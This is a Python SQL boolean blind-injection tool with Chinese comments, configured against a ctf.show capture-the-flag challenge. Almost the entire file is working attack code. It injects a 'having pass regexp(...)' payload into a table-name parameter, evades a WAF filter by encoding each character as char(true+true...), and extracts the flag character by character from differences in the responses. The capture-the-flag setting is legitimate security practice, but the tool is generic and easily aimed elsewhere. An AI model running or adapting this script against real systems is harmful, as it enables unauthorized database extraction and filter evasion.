import requests
import string
import time
import binascii

# ====================== 配置区域 - 请在这里修改参数 ======================
CONFIG = {
    # 目标URL
    'url': 'http://580d0ce4-a21a-498d-aac9-eb2fd78df51b.challenge.ctf.show/select-waf.php',
    
    # 原始字符集
    'raw_dic': string.digits + string.ascii_lowercase + '-{}_',
    
    # 是否使用16进制编码，True（是）/False（否）
    'use_hex': False,
    
    # 16进制前缀0x，不需要就直接为空
    'hex_prefix': '0x',
    
    # 是否使用WAF绕过，True（是）/False（否）
    'use_waf_bypass': True,
    
    # 请求方法：'GET' 或 'POST'
    'method': 'POST',
    
    # 参数配置 ，payload,{flag}是盲注的位置
    'params': {
        'tableName': "ctfshow_user group by pass having pass regexp({flag})"
    },
    
    # 回显判断条件，有这个说明成功
    'success_indicator': 'user_count = 1',
    
    # 已知的flag前缀（原始字符串形式）
    'known_prefix_raw': 'ctfshow{',
    
    # flag后缀（通配符或其他字符）- 与主体使用相同编码方式
    # 可以是'%', '_', '*', 或其他任何字符
    'flag_suffix': '%',  
    
    # 是否在每次猜测时都添加后缀，True（是）/False（否），waf绕过时不需要通配符后缀
    'always_add_suffix': False,
    
    # 最大尝试字符数
    'max_length': 50,
    
    # 请求头
    'headers': {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Content-Type': 'application/x-www-form-urlencoded'
    },
    
    # 调试模式，True（是）/False（否）
    'debug': False,
    
    # 请求超时
    'timeout': 10,
    
    # WAF绕过时是否添加^锚点，True（是）/False（否）
    'use_regex_anchor': True
}
# ====================== 配置区域结束 ======================

def str_to_hex(s):
    """将字符串转换为16进制字符串（不包含0x前缀）"""
    try:
        return binascii.hexlify(s.encode()).decode()
    except:
        return ''.join(f'{ord(c):02x}' for c in s)

def convert_for_waf(strs):
    """WAF绕过转换函数，将字符串转换为char(true+true...)形式"""
    t = 'concat('
    for s in strs:
        if s == "'":
            # 处理单引号
            t += "char(true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true+true),"
            continue
        
        ascii_val = ord(s)
        t += f'char(true' + '+true' * (ascii_val - 1) + '),'
    
    return t[:-1] + ")"

def encode_string(s, use_hex, use_waf_bypass, hex_prefix, use_regex_anchor=False):
    """根据配置对字符串进行统一编码"""
    if use_waf_bypass:
        if use_regex_anchor and not s.startswith('^'):
            s = '^' + s
        return convert_for_waf(s)
    
    if use_hex:
        hex_str = str_to_hex(s)
        return f"{hex_prefix}{hex_str}"
    
    # 普通模式，直接返回
    return s

def blind_inject():
    """执行布尔盲注"""
    url = CONFIG['url']
    raw_dic = CONFIG['raw_dic']
    use_hex = CONFIG['use_hex']
    hex_prefix = CONFIG['hex_prefix']
    use_waf_bypass = CONFIG['use_waf_bypass']
    method = CONFIG['method'].upper()
    params_template = CONFIG['params']
    success_indicator = CONFIG['success_indicator']
    known_prefix_raw = CONFIG['known_prefix_raw']
    flag_suffix = CONFIG['flag_suffix']
    always_add_suffix = CONFIG['always_add_suffix']
    max_length = CONFIG['max_length']
    headers = CONFIG['headers']
    debug = CONFIG['debug']
    timeout = CONFIG['timeout']
    use_regex_anchor = CONFIG['use_regex_anchor']
    
    # 验证后缀配置
    if len(flag_suffix) != 1 and always_add_suffix:
        print("[!] 警告：flag_suffix配置为多个字符，但在always_add_suffix=True时建议使用单字符")
        print(f"[i] 当前后缀: '{flag_suffix}'")
    
    # 初始化current_flag（原始字符串形式，不含后缀）
    current_flag_raw = known_prefix_raw
    print(f"[+] 开始盲注，已知前缀: '{known_prefix_raw}'")
    print(f"[+] flag后缀: '{flag_suffix}' (将与主体使用相同编码方式)")
    print(f"[+] 使用 {method} 方法，目标URL: {url}")
    
    # 显示编码方式
    if use_hex:
        print(f"[+] 编码方式: 16进制 (前缀: {hex_prefix})")
        # 测试编码
        test_full = known_prefix_raw + flag_suffix
        test_encoded = encode_string(test_full, use_hex, use_waf_bypass, hex_prefix)
        print(f"[i] 编码测试: '{test_full}' -> {test_encoded}")
    elif use_waf_bypass:
        print(f"[+] 编码方式: WAF绕过 (char(true+true...)格式)")
        test_full = known_prefix_raw + flag_suffix
        test_encoded = encode_string(test_full, use_hex, use_waf_bypass, hex_prefix, use_regex_anchor)
        print(f"[i] 编码测试: '{test_full}' -> {test_encoded[:100]}...")
    else:
        print(f"[+] 编码方式: 原始字符串")
    
    print(f"[+] 成功判断条件: '{success_indicator}'")
    print("-" * 50)
    
    try:
        # 准备字符集
        if use_hex:
            working_dic = [f"{ord(c):02x}" for c in raw_dic]
            print(f"[+] 16进制字符集: {working_dic[:10]}... (共{len(working_dic)}个字符)")
        else:
            working_dic = list(raw_dic)
        
        # 计算起始位置
        start_pos = len(known_prefix_raw)
        
        for position in range(start_pos, max_length):
            found_char = False
            print(f"\n[+] 正在猜测第 {position + 1} 个字符 (位置 {position})...")
            print(f"[+] 当前flag (原始): '{current_flag_raw}'")
            
            for char in working_dic:
                # 处理16进制字符集的情况
                char_raw = chr(int(char, 16)) if use_hex and len(char) == 2 else char
                
                # 构造完整字符串：当前flag + 新字符 + 后缀
                full_string = current_flag_raw + char_raw
                if always_add_suffix:
                    full_string += flag_suffix
                
                # 根据配置进行统一编码
                encoded_flag = encode_string(
                    full_string, 
                    use_hex, 
                    use_waf_bypass, 
                    hex_prefix, 
                    use_regex_anchor
                )
                
                # 构造payload
                payload = {}
                for param_name, param_value in params_template.items():
                    # WAF绕过模式下处理单引号
                    if use_waf_bypass:
                        param_value = param_value.replace("like '{flag}'", "like {flag}")
                        param_value = param_value.replace("LIKE '{flag}'", "LIKE {flag}")
                    
                    payload[param_name] = param_value.format(flag=encoded_flag)
                
                if debug:
                    print(f"[*] 尝试字符: '{char_raw}' (编码: {char})")
                    print(f"[*] 完整字符串: '{full_string}'")
                    print(f"[*] 编码后: {encoded_flag}")
                    print(f"[*] 构造参数: {payload}")
                
                try:
                    # 发送请求
                    if method == 'GET':
                        response = requests.get(url, params=payload, headers=headers, timeout=timeout)
                    elif method == 'POST':
                        response = requests.post(url, data=payload, headers=headers, timeout=timeout)
                    else:
                        print(f"[!] 不支持的请求方法: {method}")
                        return
                    
                    if debug:
                        print(f"[*] 响应状态码: {response.status_code}")
                        print(f"[*] 响应内容: {response.text[:200]}...")
                    
                    # 判断是否成功
                    if success_indicator in response.text:
                        print(f"[+] 找到字符: '{char_raw}'")
                        current_flag_raw += char_raw
                        found_char = True
                        
                        print(f"[✓] 当前flag (原始): '{current_flag_raw}'")
                        
                        # 检测结束符
                        if char_raw == '}':
                            print("[+] 检测到flag结束符 '}'，可能已完整获取flag")
                            print(f"[🎉] 完整flag (原始): '{current_flag_raw}'")
                            
                            # 显示编码后的完整flag
                            final_encoded = encode_string(
                                current_flag_raw + (flag_suffix if always_add_suffix else ''),
                                use_hex,
                                use_waf_bypass,
                                hex_prefix,
                                use_regex_anchor
                            )
                            print(f"[🎉] 完整flag (编码后): {final_encoded}")
                            
                            return current_flag_raw
                        
                        break
                
                except requests.exceptions.RequestException as e:
                    print(f"[!] 请求出错: {e}")
                    time.sleep(1)
            
            if not found_char:
                print(f"[!] 在第 {position + 1} 个字符位置未找到匹配字符")
                print(f"[?] 当前已获取: '{current_flag_raw}'")
                
                # 后缀相关的调试信息
                if always_add_suffix:
                    suffix_encoded = encode_string(flag_suffix, use_hex, use_waf_bypass, hex_prefix)
                    print(f"[?] 当前后缀 '{flag_suffix}' 编码为: {suffix_encoded}")
                
                print("[!] 可能原因:")
                print("    1. 字符集不完整")
                print("    2. 后缀配置不正确")
                print("    3. 编码方式不匹配")
                print("    4. 回显判断条件不正确")
                
                user_input = input("[?] 是否继续尝试？(y/n): ").strip().lower()
                if user_input != 'y':
                    print(f"[✓] 最终结果: '{current_flag_raw}'")
                    return current_flag_raw
    
    except KeyboardInterrupt:
        print("\n[!] 用户中断操作")
        print(f"[✓] 当前结果: '{current_flag_raw}'")
        return current_flag_raw

if __name__ == "__main__":
    print("=" * 60)
    print("          SQL 布尔盲注工具 - 灵活后缀配置版")
    print("=" * 60)
    
    # 显示当前配置
    print("[i] 当前配置:")
    print(f"    URL: {CONFIG['url']}")
    print(f"    编码方式: {'16进制' if CONFIG['use_hex'] else 'WAF绕过' if CONFIG['use_waf_bypass'] else '原始字符串'}")
    print(f"    已知前缀: '{CONFIG['known_prefix_raw']}'")
    print(f"    Flag后缀: '{CONFIG['flag_suffix']}'")
    print(f"    后缀处理: {'始终添加' if CONFIG['always_add_suffix'] else '不添加'}")
    
    # 后缀编码测试
    suffix_test = CONFIG['flag_suffix']
    suffix_encoded = encode_string(
        suffix_test, 
        CONFIG['use_hex'], 
        CONFIG['use_waf_bypass'], 
        CONFIG['hex_prefix']
    )
    print(f"    后缀编码测试: '{suffix_test}' -> {suffix_encoded}")
    
    print("-" * 50)
    
    # 执行盲注
    result = blind_inject()
    
    print("\n" + "=" * 60)
    print(f"执行结果: '{result}'")
    print("=" * 60)
